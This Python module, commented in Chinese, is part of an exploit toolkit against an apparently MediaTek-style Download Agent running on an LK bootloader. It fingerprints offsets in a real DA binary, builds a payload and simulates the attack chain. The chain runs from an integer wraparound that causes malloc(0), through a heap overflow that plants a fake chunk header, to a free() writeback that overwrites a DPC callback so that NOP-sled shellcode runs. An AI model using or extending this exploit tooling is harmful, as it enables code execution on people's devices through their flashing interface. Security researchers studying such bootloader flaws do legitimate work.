"""全链路仿真 (文章 §2.1–§2.5 设备侧行为模型 + §3.4 利用状态判据)。

静态层: fp.derive 从真实 DA 推导 read_host_file/allocator/dpc_dispatch 等偏移。
运行时层: LK 的 DPC 结构与堆池为运行时分配 — Device 模型按文章机制构造布局
(DPC 结构 malloc 于堆池, 堆池位于 DA 镜像之后, sled 取池内 90% 处),
对应真机上由串口观测获得的绝对值。shellcode 语义执行只解码 shellcode.py 的编码。
"""

import struct

from . import fp as fpmod
from . import payload as plmod
from . import shellcode as sc
from .da import DAFile

HEAP_MAGIC = plmod.HEAP_MAGIC
# 仿真堆池大小 — 文章未给绝对值 (只说"堆池在镜像之后"), 按 LK miniheap
# 典型池大小设定; 真机绝对地址由串口观测获得。
HEAP_SIZE = 0x32000000


class SimError(AssertionError):
    pass


class Device:
    """DA2 命令循环 + LK miniheap 的行为模型。"""

    HEAP_WIN = 0x8000

    def __init__(self, fpo, da2_len):
        self.fpo = fpo
        self.base = fpo["base_va"]
        # 运行时布局 (真机上由串口/内存观测获得, 此处按 LK 机制构造)
        self.heap_base = (self.base + da2_len + 0xFFFFF) & ~0xFFFFF
        self.aio_hdr = self.heap_base + 0x200
        self.dpc = self.heap_base + 0x400          # dpc 结构 malloc 于堆池
        self.sled_va = self.heap_base + (HEAP_SIZE // 10) * 9  # 池内 90%
        self.freelist_head_addr = self.heap_base + 0x100
        self.dpc_mem = bytearray(0x40)
        struct.pack_into("<Q", self.dpc_mem, 0x10, 0x40001234)  # 原回调 (非零)
        struct.pack_into("<Q", self.dpc_mem, 0x00, 0x11223344)
        self.result_reg = 0x2A
        self.da_mem = bytearray(da2_len)           # DA 镜像 (含 .bss, 可写)
        self.heap_mem = bytearray(self.HEAP_WIN)
        self.regs = {}
        self.pc = None
        # setup_heap 之前不存在 sled 映射; 预先置空, 否则 _route 走 sled 分支时
        # 抛 AttributeError 而不是 SimError (cmd_payload 只构造 Device 不 setup_heap)
        self.sled = b""
        self.sled_len = 0
        self.alive = True
        self.events = []
        self.mem_write64(self.freelist_head_addr, 0)

    # ---- 内存路由

    def _route(self, va, n):
        if self.dpc <= va < self.dpc + len(self.dpc_mem):
            return self.dpc_mem, va - self.dpc
        if self.heap_base <= va < self.heap_base + self.HEAP_WIN:
            return self.heap_mem, va - self.heap_base
        if self.sled_va <= va < self.sled_va + self.sled_len:
            return self.sled, va - self.sled_va
        if self.base <= va < self.base + len(self.da_mem):
            return self.da_mem, va - self.base
        raise SimError(f"memory OOB at {va:#x} ({n}B)")

    def mem_write_bytes(self, va, data):
        buf, off = self._route(va, len(data))
        if off + len(data) > len(buf):
            raise SimError(f"overflow at {va:#x}")
        buf[off:off + len(data)] = data

    def mem_read_bytes(self, va, n):
        buf, off = self._route(va, n)
        return bytes(buf[off:off + n])

    def mem_write64(self, va, val):
        self.mem_write_bytes(va, struct.pack("<Q", val & 0xFFFFFFFFFFFFFFFF))

    def mem_read64(self, va):
        return struct.unpack("<Q", self.mem_read_bytes(va, 8))[0]

    # ---- 堆 (文章 §2.2 几何)

    def setup_heap(self, payload_sled_bytes):
        self.sled = payload_sled_bytes
        self.sled_len = len(self.sled)
        self.aio_hdr = self.heap_base + 0x200
        self.min_block = self.aio_hdr - 8
        self.mem_write_bytes(self.aio_hdr,
                             struct.pack("<QQQ", 0, 0x13A0, HEAP_MAGIC))
        self.events.append(f"heap: AIO chunk hdr @ {self.aio_hdr:#x} size 0x13A0")
        self.events.append(f"runtime: heap={self.heap_base:#x} dpc={self.dpc:#x} "
                           f"sled={self.sled_va:#x} (仿真布局, 真机由串口观测)")

    def malloc0(self):
        self.events.append(
            "host: total_length=0xFFFFFFFC → capacity=(u32)0xFFFFFFFC+4=0 → malloc(0)")
        return self.min_block

    def free(self, hdr):
        prev, size, magic = struct.unpack("<QQQ", self.mem_read_bytes(hdr, 24))
        if magic != HEAP_MAGIC:
            raise SimError(f"free: bad magic {magic:#x} @ {hdr:#x}")
        self.mem_write_bytes(prev + 0x10, struct.pack("<Q", size))
        self.events.append(f"free: writeback size={size:#x} → [{prev + 0x10:#x}]")
        old_head = self.mem_read64(self.freelist_head_addr)
        self.mem_write_bytes(hdr, struct.pack("<Q", old_head))
        self.mem_write64(self.freelist_head_addr, hdr)
        self.events.append(f"free: node {hdr:#x} → freelist head (next={old_head:#x})")
        return old_head

    # ---- shellcode 语义执行

    def sled_word(self, va):
        return struct.unpack("<I", self.mem_read_bytes(va, 4))[0]

    def _base(self, rn):
        """LDR/STR 基址寄存器: 31 号在基址位置是 SP, 不是 XZR。"""
        if rn == 31:
            return self.regs.get(31, 0)
        return self.regs[rn]

    def exec_shellcode(self):
        steps = 0
        while True:
            w = self.sled_word(self.pc)
            if w == fpmod.NOP64:
                self.pc += 4
            elif (w >> 23) & 0x3F == 0x25:  # wide-immediate family (MOVZ/N/K)
                sf, opc = w >> 31, (w >> 29) & 3
                hw = (w >> 21) & 3
                imm = (w >> 5) & 0xFFFF
                rd = w & 0x1F
                mask = 0xFFFFFFFFFFFFFFFF if sf else 0xFFFFFFFF
                val = (imm << (hw * 16)) & mask
                if opc == 2:    # MOVZ
                    self.regs[rd] = val
                elif opc == 3:  # MOVK
                    self.regs[rd] = self.regs.get(rd, 0) | val
                elif opc == 0:  # MOVN
                    self.regs[rd] = (~val) & mask
                else:           # opc == 1 在该族里未分配, 不能当 MOVN 执行
                    raise SimError(f"reserved wide-move opc=1 {w:#010x} @ {self.pc:#x}")
                self.pc += 4
            elif (w & 0xFFC00000) == 0xF9400000:
                rt, rn, imm = w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 8
                v = self.mem_read64(self._base(rn) + imm)
                if rt != 31:          # LDR xzr = 丢弃结果
                    self.regs[rt] = v
                self.pc += 4
            elif (w & 0xFFC00000) == 0xF9000000:
                rt, rn, imm = w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 8
                # STR xzr = 写 0 (shellcode 靠这条清 DPC), 不能读 regs[31]
                v = 0 if rt == 31 else self.regs.get(rt, 0)
                self.mem_write64(self._base(rn) + imm, v)
                self.pc += 4
            elif w in (0xD5033F9F, 0xD5033FDF):
                self.pc += 4
            elif (w & 0xFFFFFC1F) == 0xD61F0000:
                self.pc = self.regs[(w >> 5) & 0x1F]
                if self.pc == self.loop_va:
                    return
            else:
                raise SimError(f"unknown instruction {w:#010x} @ {self.pc:#x}")
            steps += 1
            if steps > 200000:
                raise SimError("shellcode runaway")

    def dispatch(self):
        cb = struct.unpack_from("<Q", self.dpc_mem, 0x10)[0]
        self.events.append(f"DPC CALL cb={cb:#x}")
        if cb == 0:
            self.alive = False
            return
        self.pc = cb
        self.exec_shellcode()
        self.events.append("START-CMD")


def run(da_path):
    with open(da_path, "rb") as f:
        data = f.read()
    d = DAFile(data)
    da2 = d.da2()
    if da2 is None:
        raise SimError("DA2 region not found")
    code = d.bytes_of(da2)
    fpo = fpmod.derive(code, declared_base=da2.addr)
    for k in ("read_host_file", "allocator", "dpc_dispatch", "free_writeback"):
        if not fpo[k]["hit"]:
            raise SimError(f"static fingerprint missing: {k}")

    dev = Device(fpo, len(code))
    dev.loop_va = dev.base + fpo["dpc_dispatch"]["off"]  # 派发点 = 循环内位置

    # payload 用运行时值构造 (静态偏移 + Device 布局)
    freelist_head = dev.freelist_head_addr
    p = plmod.build("a64", dpc=dev.dpc, sled_va=dev.sled_va,
                    loop_va=dev.loop_va, freelist_head=freelist_head,
                    fake_addr=dev.aio_hdr, sled_words=0x400)
    dev.setup_heap(struct.pack(f"<{len(p['sled'])}I", *p["sled"]))

    # Stage 1: 回绕触发 → malloc(0) → 溢出覆写邻块头 (前 8B 留最小块内)
    P = dev.malloc0()
    if P + 8 != dev.aio_hdr:
        raise SimError("geometry: min block not adjacent to AIO chunk")
    dev.mem_write_bytes(P, p["stream"])
    dev.events.append("data_ack=true (溢出流已被设备接收)")
    hdr_now = struct.unpack("<QQQ", dev.mem_read_bytes(dev.aio_hdr, 24))
    if hdr_now != (dev.dpc, dev.sled_va, HEAP_MAGIC):
        raise SimError(f"fake chunk not landed: {[hex(x) for x in hdr_now]}")
    dev.events.append(f"overflow: fake chunk @ {dev.aio_hdr:#x} "
                      f"(prev={dev.dpc:#x}, size={dev.sled_va:#x})")

    # Stage 2: XML 解析完成 → free → 任意写 (size=sled → dpc.cb)
    old_head = dev.free(dev.aio_hdr)
    cb_now = struct.unpack_from("<Q", dev.dpc_mem, 0x10)[0]
    if cb_now != dev.sled_va:
        raise SimError(f"arbitrary write missed cb slot: {cb_now:#x}")
    dev.events.append(f"arbitrary write: dpc.cb = {cb_now:#x} (sled)")

    # Stage 3: 派发 → NOP 走行 → shellcode → 回循环
    dev.dispatch()

    checks = {
        "writeback_hit_cb": cb_now == dev.sled_va,
        "dpc_call_emitted": any("DPC CALL" in e for e in dev.events),
        "start_cmd_after_dpc": any("START-CMD" in e for e in dev.events),
        "dpc_cleared": not any(dev.dpc_mem),
        "result_reg_zero": dev.regs.get(9, 1) == 0,
        "freelist_unlinked": dev.mem_read64(dev.freelist_head_addr) == old_head,
        "loop_alive": dev.alive and dev.pc == dev.loop_va,
    }
    if not all(checks.values()):
        raise SimError(f"checks failed: {checks}")
    return {
        "checks": checks,
        "events": dev.events,
        "static_fingerprints": {
            k: (v if not isinstance(v, dict) else
                {kk: vv for kk, vv in v.items() if kk != "off"})
            for k, v in fpo.items()},
        "runtime_layout": {"heap_base": hex(dev.heap_base), "dpc": hex(dev.dpc),
                           "sled_va": hex(dev.sled_va),
                           "note": "仿真构造 (真机由串口观测)"},
        "payload": plmod.describe(p),
        "da": d.to_dict(),
        "da_path": da_path,
    }
